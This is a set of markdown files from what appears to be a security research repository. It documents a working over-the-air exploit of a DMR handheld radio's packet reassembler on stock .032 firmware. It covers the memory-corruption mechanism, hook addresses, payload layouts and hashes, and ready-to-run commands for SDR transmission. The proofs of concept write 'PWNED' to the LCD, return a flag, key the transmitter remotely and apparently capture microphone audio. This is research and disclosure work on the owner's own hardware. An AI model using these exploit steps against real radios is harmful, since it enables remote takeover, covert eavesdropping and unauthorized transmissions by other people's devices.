Tested upstream checkout `2f49dba866b568e95485b25e8e6c6a8153685d74`; reviewed newer upstream notes through `2073404461a3dbc13177eff922c3131199dbeba7`. Four physical PoCs are complete: **RF-to-CPS RCEFLAG**, **RF-to-visible PWNED on the LCD**, **bounded RX-to-TX**, and **sustained hotmike with independently captured and decoded DMR/AMBE audio**. See `HARDWARE_RESULT.md`, `STOCK_RESULT.md`, `SCREEN_RESULT.md`, `TX_RESULT.md`, and `HOTMIKE_RESULT.md`. They use one self-completing reassembler message; no firmware flashing was needed. Inspect visible behavior before querying CPS: the stock PSEARCH session timeout reboots the radio and removes the RAM payload. The initial review below was performed before these hardware results.

<a id="doc-rfproofs-tools-readme-md--findings"></a>
#### Findings

The two memory-corruption mechanisms are real. The evidence must distinguish an overflowing copy, controlled execution of selected firmware instructions, a redirect under the running scheduler, reception through the modem/decoder, and the final physical effect. Each has a different possible failure.

* **APRS:** actual `.032` prologue, copy and epilogue reproduce control of r4–r11 and the saved return PC at record+116. The receive-to-store route remains unproven; the latest upstream history retracts the earlier PSEARCH-based crash observations and records a clean 76–600-byte receive sweep. Do not treat direct function-entry experiments as RF reachability. The text/SMS display-copy lead is separate work.
* **Reassembler:** the actual instructions at `0x03025064..0x03025084`, including the real `memcpy`, reproduce the counter hijack. The source is `sp+0x22`, r5 is the struct, and the code reloads the counter after copying. `V = target - 0x3c02e - 10` is correct. The existing tick-hook caller also executes RAM code and returns correctly. The published hardware write records and new P6/P8/P9 records are valuable evidence; the RadioFoundry `PGO!` playground is a different target.
* **dbg2 observer effect:** its slow critical-section service reclaims `0x423ec`; `is_code()` rejects `0x43000` as a chained previous hook. Measured locally: the hook ran while dbg2 was idle; one INFO request restored `0x030e112e`; the payload counter stayed at 204 while the OS tick advanced from 535 to 635. Polling can suppress the thing being measured. The shipped LED-v2 preflight expectation `hook==0` is incompatible with an initialized dbg2.
* **Binary-write footprint:** `screen_content()` always adds a NUL. A 10-byte hook block therefore becomes 20 bytes. A self-completing packet also appends padding and CRC, so a requested 8-byte marker has a 20-byte redirected footprint. Preserve the whole affected window, not only the first pointer or two adjacent bytes. Block 81 itself writes ten bytes over the counter and neighboring reassembly state.
* **HackRF encoding:** the old `write_cu8()` adds 128 and writes unsigned bytes, then sends them directly with `hackrf_transfer`. That tool's raw format is signed 8-bit I/Q. This is an independent signal-format problem; a constant-envelope modulator does not make the wrong byte encoding correct. See the [official HackRF tool documentation](https://github.com/greatscottgadgets/hackrf/blob/main/docs/source/hackrf_tools.rst).
* **QEMU:** the new access-error warning is reproducible. The pinned CPU overlay silently returned zero for an unmapped read. The small `csky-access-error.patch` makes it enter stock vector 2 instead. All local primitive tests were rerun after that fix. The board model still does not prove real RF decoding, cache behavior, analog output, or scheduling timing.
* **TX:** `bug2_rx2tx.py` uses RadioFoundry's test protocol and addresses. The stock `txburst` calls the low-level PA enable/disable routines from a tick hook; those routines perform a larger sequence, and the ramp code calls a mutex path. Calling them from ISR context is not a demonstrated stock PTT request. A keyed PA is also not evidence of microphone audio or a complete DMR transmission.

The new `QEMU_1to1` port is useful for learning the kernel and ABI, but it is not a replacement for the stock image: its own fidelity audit records approximate completion/bitmap logic and unresolved real-block sequencing/stride. Its README's older TCB/context offsets also conflict with the newer hardware-validated catalog. Start with Micrium's [context-switch documentation](https://micrium.atlassian.net/wiki/spaces/osiiidoc/pages/131358/Context%2BSwitching), then inspect the actual CPU port and stock restore instructions. On this stock build, the two-stage PC words are `StkPtr+0x40` and `+0x48`; `+0x34` is r13. No ASLR does not make a task's live saved SP constant.

<a id="doc-rfproofs-tools-readme-md--reproduce-locally"></a>
#### Reproduce locally

Python dependencies: `numpy`, `bitarray`, `pyserial`. The existing repository provides the packet/FEC code and LED payloads. QEMU build prerequisites are those of upstream QEMU. The bootstrap pins the CPU and board sources, applies only the CPU access-error correction, and leaves the actual vendor parser bytes unchanged.

```sh
bash RFProofs/tools/bootstrap_qemu.sh
python3 RFProofs/tools/prepare_qemu.py --out RFProofs/evidence/images
python3 RFProofs/tools/make_oneshot.py
python3 RFProofs/tools/test_packet_lab.py
python3 RFProofs/tools/qemu_stock_probe.py --mode aprs --out RFProofs/evidence/aprs.json
python3 RFProofs/tools/qemu_stock_probe.py --mode fragment --out RFProofs/evidence/fragment.json
python3 RFProofs/tools/qemu_stock_probe.py --mode chain --out RFProofs/evidence/chain.json
python3 RFProofs/tools/qemu_stock_probe.py --mode one-shot --out RFProofs/evidence/one-shot.json
python3 RFProofs/tools/qemu_stock_probe.py --mode boot-one-shot --out RFProofs/evidence/boot-one-shot.json
python3 RFProofs/tools/qemu_stock_probe.py --mode fault-check --out RFProofs/evidence/fault-check.json
python3 RFProofs/tools/qemu_stock_probe.py --mode boot-hook --out RFProofs/evidence/stock-hook.json
python3 RFProofs/tools/qemu_stock_probe.py --mode boot-hook --probe-dbg2 \
  --image RFProofs/evidence/images/QEMU_ONLY_DO_NOT_FLASH_dbg2.bin \
  --out RFProofs/evidence/dbg2-hook.json
```

`prepare_qemu.py` reverses the documented debug-patch ranges and requires both published stock SHA-256 hashes to match. It produces a verified original and separately named emulator boot images. Re-running it requires a fresh output directory. The original full image includes the originating radio's per-unit data; use your own restore image for real hardware.

`fragment` executes the genuine copy/counter code once per decoded block. `aprs` executes the genuine prologue, memcpy and epilogue, bypassing the intervening record-list/NVM operations. `chain` delivers both code and hook through the real copy fragment, then executes the real tick-hook caller. `one-shot` delivers a single packet with code at `0x3c040`, arms the hook last, then verifies that two calls produce only one execution. `boot-one-shot` does the same under booted stock firmware, restores the interrupted CPU context, and lets a natural scheduler tick trigger the payload; locally the counter remained 1 while the OS tick advanced from 401 to 502. These are explicitly CPU/firmware experiments: their entry-point setup bypasses the RF receiver gates. `boot-hook` runs the actual scheduler and measures the debugger's interference.

<a id="doc-rfproofs-tools-readme-md--a-controlled-radio-campaign"></a>
#### A controlled radio campaign

First confirm the exact firmware hash, radio identity, DMR ID, digital channel, CC/slot, physical cable, SDR identity and a known-good ordinary receive. Keep a unique source ID/sequence per trial and save a fresh boot boundary. Avoid PSEARCH as a liveness poll. A frozen menu, an alive idle-loop debugger, a CPU exception, and a stopped RX state machine are four different outcomes.

Start with a dead-RAM marker, one complete frame, no selective retries. The plan includes the full redirected bytes and source-block CRCs:

```sh
python3 RFProofs/tools/packet_lab.py --target 0x43100 --hex 575750524f4f4632 \
  --dst 123 --src 5551212 --seq 1 --iq cs8 --out trials/marker-01
python3 RFProofs/tools/observe.py snapshot --port "$RADIO_A" \
  --target 0x43100 --length 80 --out trials/before.json
python3 RFProofs/tools/send_iq.py trials/marker-01/plan.json \
  --radio hackrf --device "$HACKRF_SERIAL" --frequency 145525000 --gain 20 \
  --reps 1 --log trials/tx-01.jsonl --fire
python3 RFProofs/tools/observe.py snapshot --port "$RADIO_A" \
  --target 0x43100 --length 80 --out trials/after.json
python3 RFProofs/tools/observe.py compare trials/before.json trials/after.json
```

For bladeRF, generate `--iq sc16q11` and use `--radio bladerf --device "$BLADERF_DEVICE"`. The sender checks the IQ hash, records command output/status, and stops on failure. Its default is to print the command; `--fire` performs transmission. The gain is a recorded experimental parameter, not a universal known-good value.

Compare **complete/retries=0/reps=1**, then reps=2, then the older **truncated/retries=4** recipe on separate fresh boots. Do not change gain, payload size and retransmission count in the same trial. Missing earlier blocks, a stale reassembly session, retry copies that overwrite the counter, and a successful write with a dead consumer must not share one “failed” label. The local arithmetic does not prove that dropped blocks are harmless.

For a pointer write, use `--mode truncated` and explicitly supply the remaining bytes of its 10-byte block with `--tail-hex`. Obtain them from the appropriate running firmware. For the stock tick hook that means preserving all six bytes at `0x423f0..0x423f5`; do not copy the historical `0x0021` assumption blindly. The planner never silently appends a string terminator in this mode.

The single-packet candidate stages the self-disarming stub in normal reassembly bytes and redirects the final block to `0x423ec`:

```sh
python3 RFProofs/tools/packet_lab.py --target 0x423ec --hex 40c00300 \
  --mode truncated --tail-hex "$VERIFIED_SIX_NEIGHBOR_BYTES" \
  --stage-payload RFProofs/tools/oneshot.bin --dst "$RADIO_ID" --seq 2 \
  --iq sc16q11 --out trials/one-shot
```

This candidate is **QEMU-instruction-tested, not RF-validated**. Its code is transient until the first tick; another received packet can overwrite it. Start with the instrumented radio, use a write watch to prove delivery, and measure `0x43200` only after the payload should have self-disarmed. A steady LED alone is a weaker oracle because normal UI code may overwrite it. For a longer-lived payload, retain the separate “stage code, then arm pointer” sequence: those writes solve a real placement problem.

The stock CPS port can be recorded without transmitting requests:

```sh
python3 RFProofs/tools/observe.py serial --port "$RADIO_B" --seconds 60 --out trials/uart.jsonl
```

The recorder keeps RTS/DTR low and never sends PSEARCH or debugger traffic. Give the port to only one client at a time. For dbg2, `quiet` releases UART ownership but is itself a debugger request; do it before arming a payload, and account separately for tick-hook rearming.

<a id="doc-rfproofs-tools-readme-md--finishing-rx-to-tx"></a>
#### Finishing RX-to-TX

Establish a **manual PTT-down/held/PTT-up baseline** before changing control flow. `observe.py tx` records the stock modem work mode, Layer-2 control, FM PTT, DAC-B, GPIO state, tick and current task. Run it while operating the physical PTT, then again for the candidate. Use an independent conducted RF capture to distinguish an RX signal, a PA bias change, a carrier, correctly framed TX, and microphone audio.

```sh
python3 RFProofs/tools/observe.py tx --port "$RADIO_A" --label manual-ptt \
  --seconds 15 --out trials/manual-ptt.jsonl
python3 RFProofs/tools/observe.py tasks --port "$RADIO_A" --out trials/tasks.json
```

The task scan covers the full stock BSS. The older PoC scan starts at `0x34000`, which excludes the reported `sysint` TCB at `0x33f70`. Re-read any victim StkPtr immediately before use; enumerate and inspect the task that actually runs the desired stock operation. For the first controlled execution, use the existing dbg2 CALL/marker tools. For the eventual OTA redirect, prefer a task-context path that requests the normal firmware TX state transition and later requests RX. A tick ISR is an appropriate place for a small counter/flag update, but a poor place for mutex-taking RF routines. A vector overwrite also needs a demonstrated triggering interrupt. A callback slot needs its normal event producer, not merely a nonzero pointer.

The owner has now observed the normal PTT transition and return to RX after one RF-delivered payload on pristine stock; see `TX_RESULT.md`. Independent HackRF capture has also confirmed on-channel RF emission and release; microphone-audio verification remains outstanding.

<a id="doc-rfproofs-tools-readme-md--local-evidence"></a>
#### Local evidence

The `RFProofs/evidence/` files include the original and corrected unmapped-access test, stock APRS register dump, per-block write traces, delivered-payload execution, two-tick one-shot test, scheduler A/B, generated IQ manifest, smoke-test logs and CPU style-check log. Large firmware/IQ/dependency trees are local working inputs; they are not needed in a review patch. The small distributable bundle contains the new tools and JSON/log evidence only.


---

<a id="doc-rfproofs-tools-screen-result-md"></a>
## RFProofs/tools/SCREEN_RESULT.md

<a id="doc-rfproofs-tools-screen-result-md--rf-delivered-pwned-display-payload"></a>
### RF-delivered PWNED display payload

On December 7, 2026, the attached DM-32UV accepted a normal CPS reboot, received one 8.94-second bladeRF transmission, and returned `06 52 43 45 46 4c 41 47` (ACK + `RCEFLAG`). The final payload withholds that flag until the stock text renderer has returned at least once. The owner subsequently replayed the transmit-only instructions and confirmed **PWNED on the physical LCD**. This is the second completed physical PoC, alongside the serial-flag PoC. The physical radio's dbg2 INFO command was silent, so no direct hardware draw-counter reading or photograph is claimed. No firmware flash, debugger memory write, debugger CALL, or debugger hook installation was used on the radio.

**Correction after the user's manual observation:** the automatic test queried CPS before leaving the radio unattended. `PSEARCH` enters a stock CPS session whose timeout resets the radio, clearing this RAM payload. The earlier claim that the payload was left running was therefore incorrect. `qemu_cps_lifecycle.py` reproduces this on the exact `.032` image: first reply `RCEFLAG`, then the idle hook clears, and a later reply is `DP570UV`. Evidence: `RFProofs/evidence/screen/cps-lifecycle-01/result.json`. Inspect the physical display before querying CPS.

The exact decoded packet passes both reconstructed stock `.032` and stock+dbg2 QEMU images. Both execute the original header/block handlers and natural scheduler, call the draw routine in `task TmrHnd`, return the CPS flag, and produce the same RGB565 pixels spelling `PWNED`. See `RFProofs/evidence/screen/qemu-stock-03/after.png`, `qemu-dbg2-03/after.png`, and their `result.json` pixel checks. QEMU injects at the decoded RX-buffer boundary; the physical trial closes the separate RF-delivery gap. The emulator images contain documented boot/auth accommodations and are never radio-flash images.

<a id="doc-rfproofs-tools-screen-result-md--why-this-hook-works"></a>
#### Why this hook works

The common µC/OS-III idle hook at `0x423fc` runs a short returning resident routine at `0x43000`. Its display portion uses the OS tick to queue at most one draw every 128 ticks. If the stock deferred-callback slot `0x3e16c` is empty, it stores callback `0x43160` and calls stock event-post routine `0x03054c4c` with bit 4. The real consumer at `0x03032aa0`, reached from the firmware's timer-handler task, calls and clears the deferred callback. The callback invokes stock `.032` text renderer `0x03018578` with row 290, column 6, text `PWNED`, white foreground and black background. This places text over the bottom-left soft-key label. The renderer takes its own LCD bus lock; the idle hook itself performs no drawing or blocking lock acquisition.

The payload preserves the existing red/green LED phase. Its CPS identification wrapper returns the flag only when the draw-completion counter is nonzero; otherwise it tail-calls the original CPS transmit function unchanged. It records draw count at `0x43210` and executing TCB at `0x43214`. These addresses and stock function signatures are for `.032`; the `.048` reverse-engineering corpus has different function addresses. The deferred slot is a shared stock resource, so this is a bench demonstration, not a production-quality UI extension.

The 200-byte installer and 512-byte resident total 712 bytes. They fit before the packet's CRC-fixup region. The complete F=1 message contains exactly 83 data blocks after 64 acquisition bursts. Block 81 redirects the reassembly count; block 82 installs the initial idle pointer while preserving its six neighboring bytes. There is no selective retry train or second arming transmission. CPS/debug traffic stays silent during RF reception.

| Artifact | SHA-256 |
|---|---|
| Stage | `f0effc4de8589c4074d83f0bd5f753ea4a1c7a94166041078b43443c6ce95d16` |
| Resident | `3234247007dd4de10dbb7f79d0b20f8532921aff8b1626f0e7ef79e00c548de9` |
| Decoded frames | `0d4fcafa512436c17616027308bfcafb4acafb38f6e7992a4552c533026672cb` |
| RF waveform | `83aa04781adf7f13d7203d1653300c33130e1aeb22ff83bab3adb14afe34d2b2` |
| PWNED pixel rectangle | `46023c4d0cacf2e002704dd54cb7d90ab3c8ed09337ea786d67cc482bae6977a` |

<a id="doc-rfproofs-tools-screen-result-md--replay-on-the-attached-radio"></a>
#### Replay on the attached radio

The archive is an overlay for upstream commit `2f49dba866b568e95485b25e8e6c6a8153685d74`. Latest upstream `2073404461a3dbc13177eff922c3131199dbeba7` was fetched and its new IQ-decode/crypto-independence notes reviewed; those documentation commits were not needed to change this tested checkout. Channel 8 is 145.525 MHz, CC1, slot 1, private destination 123. Use a new output directory for every run.

```sh
# If bladeRF was unplugged, reload its volatile official xA9 FPGA first.
bladerf-host/build/output/bladeRF-cli \
  -d '*:serial=a0384546e95d4b5388979e6fff88287c' \
  -l RFProofs/evidence/hardware/fpga/hostedxA9.rbf -e 'version; info'

# Physically power-cycle the radio, select digital channel 8, then run:
python3 RFProofs/tools/manual_screen.py \
  --out RFProofs/evidence/my-screen-demo --fire
```

`manual_screen.py` sends the exact validated waveform once and never opens the serial port. Inspect the bottom-left screen label for several seconds. Keep other CPS/debug clients closed. Omit `--fire` for a command-only dry run. The helper accepts explicit `--bladerf-cli`, `--device`, `--frequency`, and `--gain` overrides. `hardware_demo.py --stock-reset` remains useful for automated flag evidence, but its final CPS query can reset the radio afterward; it is unsuitable for leaving a visible demonstration running.

The final successful physical evidence is `RFProofs/evidence/screen/hardware-cps-04/`. Trial 03 also succeeded with the earlier screen payload, whose CPS flag did not yet depend on draw completion. Attempt 01 stopped before RF because dbg2 INFO did not reply. Attempt 02 also emitted no RF: bladeRF reported that its FPGA was unloaded. The official bitstream was then reloaded, and attempts 03 and 04 succeeded. Do not use the failed attempts as reliability data for the exploit itself.

After inspecting the display, query the flag as the final step. Expect the stock CPS timeout to reboot the radio afterward:

```sh
python3 RFProofs/cps/cps_client.py query \
  --port /dev/cu.usbserial-2120 --expect flag

# Only when this radio's dbg2 service responds:
python3 RFProofs/tools/screen_check.py \
  --port /dev/cu.usbserial-2120 --out RFProofs/evidence/my-screen-check.json
```

`screen_check.py` uses a command whitelist that allows only PING, INFO, PEEK, READW and RDLIST. It requires the exact resident hash, installed hooks, named executing task and an increasing draw counter. On dbg2, release its UART ownership with `cps_flag.py --dbg2-quiet 3000` before a normal CPS query. The standalone client has no third-party Python dependencies.

<a id="doc-rfproofs-tools-screen-result-md--rebuild-and-emulate"></a>
#### Rebuild and emulate

```sh
python3 RFProofs/tools/screen_payload.py --iq sc16q11 \
  --out RFProofs/evidence/my-screen-packet
python3 RFProofs/tools/qemu_screen.py \
  --image RFProofs/evidence/images/QEMU_ONLY_DO_NOT_FLASH_stock.bin \
  --plan RFProofs/evidence/my-screen-packet/plan.json \
  --out RFProofs/evidence/my-screen-qemu-stock
python3 RFProofs/tools/qemu_screen.py --dbg2 \
  --image RFProofs/evidence/images/QEMU_ONLY_DO_NOT_FLASH_dbg2.bin \
  --plan RFProofs/evidence/my-screen-packet/plan.json \
  --out RFProofs/evidence/my-screen-qemu-dbg2
```

The broader review, prior real-stock proof, QEMU build instructions, and standalone CPS client are in `README.md`, `STOCK_RESULT.md`, `HARDWARE_RESULT.md`, and `PORTABLE_PAYLOAD.md`. A normal microphone/PTT transmit transition remains a separate unproven experiment.


---

<a id="doc-rfproofs-tools-stock-result-md"></a>
## RFProofs/tools/STOCK_RESULT.md

<a id="doc-rfproofs-tools-stock-result-md--pristine-stock-rf-to-cps-flag"></a>
### Pristine-stock RF-to-CPS flag

This is PoC 1. PoC 2 is the owner-confirmed PWNED LCD payload in `SCREEN_RESULT.md`; it uses the same delivery primitive and common idle hook, with a separate waveform.

On December 4, 2026, the owner swapped the pristine-stock radio onto the same bladeRF/Digirig setup. The unchanged waveform previously proven on stock+dbg2 succeeded twice after an acknowledged ordinary CPS reboot. There were no dbg2 requests, RAM writes, firmware patches, debugger calls, or firmware flashing in either successful stock trial.

`stock_info.py` read the normal CPS version response: `DM32.01.01.032`. A read-only codeplug inspection then confirmed channel 8 as digital, RX/TX 145.525 MHz, CC1, slot 1, radio-ID index 0, corresponding to ID 123. The historical note identifying clean-stock Radio B as ID 1 did not describe this unit's current codeplug. Evidence: `RFProofs/evidence/hardware/stock-info.json` and `stock-codeplug-info.json`.

| Trial | Result |
|---|---|
| `stock-demo-10` | Original waveform after the swap; ordinary `ACK DP570UV` |
| `stock-demo-11` | Historical ID-1 assumption; preceding reset was unacknowledged; ordinary identity |
| `stock-demo-12` | Confirmed ID 123, acknowledged stock reset, one original waveform: `ACK RCEFLAG` |
| `stock-demo-13` | New automated `--stock-reset` workflow, one original waveform: `ACK RCEFLAG` |

The exact successful reply is `06524345464c4147`; the ordinary identity is `0644503537305556`. Both successful TX logs show `repeat=1`, TX1, gain 45, and IQ SHA-256 `831aa64dc979e5ae0b965e89297a8d61de7d175430b9d751b37151f8c6008db2`. The initial miss does not establish a separate stock-only payload defect: the exact bytes later worked after a confirmed fresh boot.

<a id="doc-rfproofs-tools-stock-result-md--reproduce"></a>
#### Reproduce

From the pinned upstream checkout with this bundle extracted:

```sh
python3 RFProofs/tools/hardware_demo.py \
  RFProofs/evidence/hardware/trial-07/plan.json \
  --stock-reset --port /dev/cu.usbserial-2120 \
  --bladerf-cli "$PWD/bladerf-host/build/output/bladeRF-cli" \
  --device '*:serial=a0384546e95d4b5388979e6fff88287c' \
  --frequency 145525000 --gain 45 \
  --out RFProofs/evidence/my-stock-demo
```

`--stock-reset` sends ordinary `PROGRAM`, requires its ACK, supplies no programming data, and waits for stock's normal timeout/reboot before transmitting. It implies `--stock`, so no dbg2 commands are sent. The command stops if the reboot is not acknowledged. `--stock` alone remains available when the owner has physically power-cycled the radio. The output directory must be new.

To independently read the current firmware and channel/ID assumptions:

```sh
python3 RFProofs/tools/stock_info.py --port /dev/cu.usbserial-2120 \
  --codeplug --out RFProofs/evidence/my-stock-settings.json
```

The settings reader uses the stock CPS handshake, version queries, and read command only. Reading settings enters a CPS session; run the reset-enabled demo afterward. Do not poll serial while the RF waveform is playing. The full payload design, acquisition finding, CRC-tail fix, QEMU comparison, and earlier failed traces are documented in `HARDWARE_RESULT.md` and `PORTABLE_PAYLOAD.md`.


---

<a id="doc-rfproofs-tools-tx-result-md"></a>
## RFProofs/tools/TX_RESULT.md

<a id="doc-rfproofs-tools-tx-result-md--third-poc-rf-to-bounded-ptt-on-stock-032"></a>
### Third PoC: RF-to-bounded-PTT on stock .032

The owner confirmed that the pristine-stock `.032` radio **entered TX briefly and returned to RX** after one transmission of `RFProofs/evidence/tx/rf-candidate-01/tx.sc16q11`. The radio was physically rebooted onto digital channel 8 and its serial cable was disconnected during the trial. The transmitter log is `RFProofs/evidence/tx/hardware-stock-01.tx.jsonl`; the owner's observation is recorded in `hardware-stock-01.observation.json`. No debugger writes, debugger calls, firmware changes, or serial PTT were used to deliver or trigger this payload.

This initially established an externally observed stock PTT transition after RF reception. A subsequent independent HackRF capture proves on-channel RF after the bladeRF replay ends; see the capture section below. DSD-FME has now decoded that same capture as simplex DMR voice, CC1, source 123, destination 1, producing 2.52 seconds of speech PCM and AMBE records. See `HOTMIKE_RESULT.md` and `RFProofs/evidence/hotmike/prior-pivot-audio`. The CPS completion flag by itself would only prove that both PTT events were posted.

<a id="doc-rfproofs-tools-tx-result-md--mechanism-and-evidence"></a>
#### Mechanism and evidence

The vulnerable reassembler receives the same complete 83-block construction used by the serial and LCD PoCs. Its installer copies a 512-byte resident routine into `0x43000` and arms the common idle hook at `0x423fc`. The resident calls the stock OS flag-post wrapper `0x0300c494` with group `0x3a270` and bit `0x08`. The genuine `keys` task at `0x03012ce0` consumes that event and calls the stock PTT press handler at `0x0305b54c`. After 256 OS ticks, the resident posts bit `0x10`, which the same task consumes through its normal teardown branch at `0x03012d6a`. The controller requests each transition once and returns normally.

The installer is 204 bytes; the full staged object is 716 bytes. State lives at `0x43210`; completion is `0x43218`. The CPS wrapper substitutes RCEFLAG only after the release event has been posted. This is a bounded example, not a persistent open-microphone payload. It does not call the low-level PA-enable routine from an interrupt.

`qemu_ptt.py` first exercised the stock GPIOB11 PTT input model. `qemu_tx.py` then delivered the exact candidate through the complete stock decoded RX handlers, restored the interrupted CPU context, and observed the natural PTT consumers. Both stock and stock+dbg2 passed: press at tick 640, release at tick 896, executing task `keys`, resident bytes correct, completion set, CPS reply `06524345464c4147`. The generic emulator data chip does not provide a calibrated physical PA or microphone, so the QEMU result is a control-flow/state-transition test rather than an RF-power claim.

| Artifact | SHA-256 |
|---|---|
| Stage | `2afbc1660fef7a6f97ac5c907b1882180c466e984e66b5c092e1027fbb7606cc` |
| Resident | `ebfb926484aac78d08f373cd0f1d043b163876af1c85f6f87d30a539e489ba99` |
| RF waveform | `546175e088d9786a4b55fbf7fc6f3b249b8fd88f6226545e97fcf41b7f06363a` |

<a id="doc-rfproofs-tools-tx-result-md--manual-replay"></a>
#### Manual replay

Physically reboot the same stock `.032` radio onto digital channel 8. Keep serial/CPS clients closed or leave the serial cable disconnected. The configured parameters are 145.525 MHz, CC1, slot 1, private destination 123; bladeRF TX1, gain 45, sample rate 2,001,600, one 8.94-second waveform.

```sh
python3 RFProofs/tools/manual_tx.py \
  --out RFProofs/evidence/my-rx-to-tx --fire
```

Watch the radio as reception ends. The request begins at the next 128-tick boundary and releases 256 ticks later, approximately 2.56 seconds at the measured 100 Hz OS tick. The output directory must be new. Omit `--fire` for a dry run. If the bladeRF has been unplugged, first reload its official volatile xA9 FPGA as described in `HARDWARE_RESULT.md`.

After observing TX and return to RX, reconnect serial if desired and query once:

```sh
python3 RFProofs/cps/cps_client.py query \
  --port /dev/cu.usbserial-2120 --expect flag
```

PSEARCH can reboot the radio when its CPS session times out. Inspect the physical behavior first. The failed stock-CPS reset recorded before this trial was caused by the owner's disconnected serial cable, not a receiver or payload failure.

<a id="doc-rfproofs-tools-tx-result-md--rebuild-compare-and-capture"></a>
#### Rebuild, compare, and capture

```sh
python3 RFProofs/tools/tx_payload.py --iq sc16q11 \
  --out RFProofs/evidence/my-tx-packet
python3 RFProofs/tools/qemu_tx.py \
  --image RFProofs/evidence/images/QEMU_ONLY_DO_NOT_FLASH_stock.bin \
  --plan RFProofs/evidence/my-tx-packet/plan.json \
  --out RFProofs/evidence/my-tx-qemu-stock
python3 RFProofs/tools/qemu_tx.py --dbg2 \
  --image RFProofs/evidence/images/QEMU_ONLY_DO_NOT_FLASH_dbg2.bin \
  --plan RFProofs/evidence/my-tx-packet/plan.json \
  --out RFProofs/evidence/my-tx-qemu-dbg2
```

`rf_capture.py` prepares a simultaneous bladeRF RX1 recording and verified one-shot TX replay, including five seconds after the injected waveform and a 50 ms power trace. Its command syntax and dry run were checked; it has not yet been used with a connected RX1. The independent HackRF workflow below is the hardware-validated capture path. A separate receiver/audio recording is still needed to establish live microphone audio.

<a id="doc-rfproofs-tools-tx-result-md--independent-hackrf-capture"></a>
#### Independent HackRF capture

The owner connected HackRF One serial `000000000000000014d463dc2f7a4fe1`, physically rebooted the stock radio onto channel 8, and watched the second replay. The HackRF remained receive-only; no CPS commands were sent. The owner again confirmed TX followed by RX.

The official host tools were built from HackRF `v2026.01.3`, commit `1cfe7dfe98d333450217d50e3f3a1ad0702e000f`. The attached device retained firmware `2024.02.1` / API 1.08; no firmware update was performed. Capture settings: 8 Msamples/s, signed int8 I/Q, center 145.275 MHz, 1.75 MHz baseband filter, RF amplifier and antenna power off, LNA 0 dB, VGA 16 dB. The target at 145.525 MHz is 250 kHz off center to avoid the receiver's DC spike.

`RFProofs/evidence/tx/hackrf-pivot-01/` contains the complete 20-second / 320,000,000-byte recording, receiver and transmitter logs, power CSV, PNG/PDF figure, and analysis JSON. SHA-256 of `rx.cs8`: `819b21858271ad499dff7f4fbdf72929673e66ff69b73554e1f86f17d38710af`. HackRF reported zero overruns, and analysis found no clipped samples.

The bladeRF replay process had ended by capture time **14.270 s**. A separate on-channel RF signal was detected from approximately **14.436 to 17.205 s**, a span of **2.769 s**, followed by return to the quiet floor. Integrated 15 kHz channel power rose from a quiet median of **−82.48 dBFS** to a peak of **−7.35 dBFS**. These are relative receiver levels, not calibrated transmitter power. The plot uses 32,768-sample Hann-window FFTs, giving 4.096 ms time resolution; the command markers use file-byte counts and have additional USB/file-buffer timing uncertainty. The record proves RF emission and release; it does not establish the modulation mode or microphone contents.

```sh
bash RFProofs/tools/bootstrap_hackrf.sh
python3 -m venv --system-site-packages RFProofs/evidence/plot-venv
RFProofs/evidence/plot-venv/bin/python -m pip install matplotlib
# Physically reboot onto channel 8 before recording a new trial.
python3 RFProofs/tools/hackrf_tx_capture.py \
  --out RFProofs/evidence/my-hackrf-pivot
MPLCONFIGDIR="$PWD/RFProofs/evidence/matplotlib-cache" \
  RFProofs/evidence/plot-venv/bin/python RFProofs/tools/plot_hackrf_tx.py \
  RFProofs/evidence/my-hackrf-pivot
```

